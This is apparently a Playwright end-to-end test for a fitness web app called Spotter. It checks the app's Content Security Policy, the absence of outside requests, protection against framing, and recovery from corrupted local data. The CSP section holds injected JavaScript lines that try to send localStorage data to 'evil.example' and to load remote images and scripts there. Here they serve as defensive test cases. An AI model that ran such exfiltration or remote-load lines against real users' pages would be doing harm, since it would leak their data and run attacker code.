# The finished app (run "npm run build" and "npx vite preview --port 4173" first): the browser's list of allowed places
# holds, nothing the app needs is blocked, other sites can't put Spotter in a frame, and a broken screen doesn't lose anything.
import asyncio, json, threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from playwright.async_api import async_playwright
from browser_settings import CHROME_PATH, SHOTS

URL = "http://localhost:4173/"

class Other(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.send_header("Content-Type", "text/html"); self.end_headers()
        self.wfile.write(f'<h1>Another site</h1><iframe src="{URL}" width="390" height="700"></iframe>'.encode())
    def log_message(self, *a): pass

async def main():
    threading.Thread(target=HTTPServer(("127.0.0.1", 4999), Other).serve_forever, daemon=True).start()
    async with async_playwright() as p:
        b = await p.chromium.launch(executable_path=CHROME_PATH, args=["--use-gl=swiftshader", "--enable-webgl", "--ignore-gpu-blocklist"])
        ctx = await b.new_context(viewport={"width": 390, "height": 844}); pg = await ctx.new_page(); said = []; outside = set()
        pg.on("console", lambda m: said.append(m.text)); pg.on("pageerror", lambda e: said.append("ERROR " + str(e)))
        pg.on("request", lambda r: outside.add(r.url) if not r.url.startswith((URL, "data:", "blob:")) else None)
        blocked = lambda: [x for x in said if "Content Security Policy" in x or x.startswith("ERROR")]
        await pg.goto(URL + "?demo"); await pg.wait_for_selector(".logo"); await pg.wait_for_timeout(2500)
        if await pg.locator(".screen.coach").count(): await pg.click(".screen.coach button[aria-label='Back']")
        assert await pg.evaluate("[...document.querySelectorAll('video')].some(v => v.readyState > 0) || !!document.querySelector('.post img')")
        for tab in ("Workout", "Recovery", "Profile", "Home"): await pg.get_by_role("button", name=tab, exact=True).first.click(); await pg.wait_for_timeout(1200)
        # A finished workout with its video, then an exercise in 3D. (film_test covers filming under the same rules.)
        await pg.locator("article.post .post-main").first.click(); await pg.wait_for_timeout(1500); await pg.locator(".workout-log button").first.click(); await pg.wait_for_timeout(3000)
        await pg.screenshot(path=SHOTS / "s1-exercise.png")
        assert not blocked(), blocked(); assert not outside, outside
        print("Everything the demo needs works, and it talks to nobody else")
        # Code that got in some other way can't send your data out, load more code or run text as code.
        for js in ("fetch('https://evil.example/?d=' + localStorage.length)", "new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = () => no('no'); i.src = 'https://evil.example/x.png'; })",
                   "new Promise((ok, no) => { const s = document.createElement('script'); s.onload = ok; s.onerror = () => no('no'); s.src = 'https://evil.example/x.js'; document.head.append(s); })",
                   "new Promise((ok, no) => { window.ran = 0; const s = document.createElement('script'); s.textContent = 'window.ran = 1'; document.head.append(s); window.ran ? ok() : no('no'); })"):
            try: await pg.evaluate(js); raise SystemExit("got out: " + js)
            except Exception: pass
        assert len([x for x in said if "Content Security Policy" in x]) >= 4; print("Sending data out, outside pictures, outside scripts and pasted scripts are all blocked")
        other = await ctx.new_page(); await other.goto("http://127.0.0.1:4999/"); await other.wait_for_timeout(1500)
        assert (await other.frames[1].locator("body").inner_text()).strip() == "Open Spotter"; print("Another site can't show Spotter inside itself")
        # Broken data on the phone: a page that explains, and a way to keep your workouts.
        bad = await (await b.new_context(viewport={"width": 390, "height": 844}, accept_downloads=True)).new_page(); await bad.goto(URL + "terms.html")
        await bad.evaluate("s => localStorage.setItem('spotter.v4', s)", json.dumps({"profile": {"name": "Jo", "welcomed": True}, "workouts": [{"id": "w", "title": "Push", "startedAt": 1, "exercises": 7}]}))
        await bad.goto(URL); await bad.get_by_text("Something broke").wait_for(); await bad.screenshot(path=SHOTS / "s2-oops.png")
        async with bad.expect_download() as d: await bad.get_by_role("button", name="Save my workouts to a file").click()
        assert json.loads(open(await (await d.value).path()).read())["workouts"][0]["title"] == "Push"; print("A broken screen explains itself and saves your workouts")
        for page in ("privacy.html", "terms.html"):
            await bad.goto(URL + page); assert await bad.evaluate("document.documentElement.scrollWidth <= innerWidth"); await bad.screenshot(path=SHOTS / f"s3-{page[:5]}.png", full_page=True)
        await b.close(); print("passed")
asyncio.run(main())
